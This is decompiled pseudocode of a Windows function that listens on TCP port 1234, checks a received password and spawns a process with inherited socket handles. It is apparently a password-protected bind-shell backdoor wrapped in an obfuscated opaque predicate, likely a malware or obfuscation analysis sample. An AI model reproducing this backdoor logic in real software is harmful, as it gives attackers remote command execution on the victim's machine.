extern char g_4a2164;
extern char g_4a2168;
extern char g_4a217c;
extern char g_4a218c;
extern char g_519da2;

void VM_1()
{
    unsigned int *v0;  // [bp-0x310]
    unsigned int v1;  // [bp-0x2f8]
    unsigned int *v2;  // [bp-0x2ec]
    char v3;  // [bp-0x2cc]
    char v4;  // [bp-0x284]
    char v5;  // [bp-0x274]
    char v6;  // [bp-0x264]
    char v7;  // [bp-0xd4]
    unsigned int *v9;  // eax
    unsigned int *v10;  // eax
    unsigned int *v11;  // esi
    unsigned int v12;  // eax

    WSAStartup(514, &v6);
    v9 = WSASocketA(2, 1, 6, NULL, 0, 0);
    htons(1234);
    htonl(0);
    bind(v9, &v5, 16);
    listen(v9, 1);
    v10 = accept(v9, &v5, NULL);
    v11 = v10;
    memset(&v7, NULL, 0xc8);
    recv(v11, &v7, 200, 0);
    v12 = strcmp(&v7, &g_4a2164);
    v2 = v11;
    v1 = v12;
    if (__ROL__(__ROR__(~((*((int *)(0xa0000 + (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-760, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & 4359779 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-760, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & 4359925))) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-760, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & 4359779 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-760, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & 4359925)) + 830369640) + 1, 3) - 1, 1) == 1382359763)
    {
        v0 = v2;
        send(v0, &g_4a2168, 16, 0);
        closesocket(v0);
    }
    else
    {
        send(v11, &g_4a217c, 13, 0);
        CreateProcessA(NULL, &g_4a218c, NULL, NULL, 1, 0, NULL, NULL, &v3, &v4);
    }
    security_check_cookie(3141592654);
    return;
}
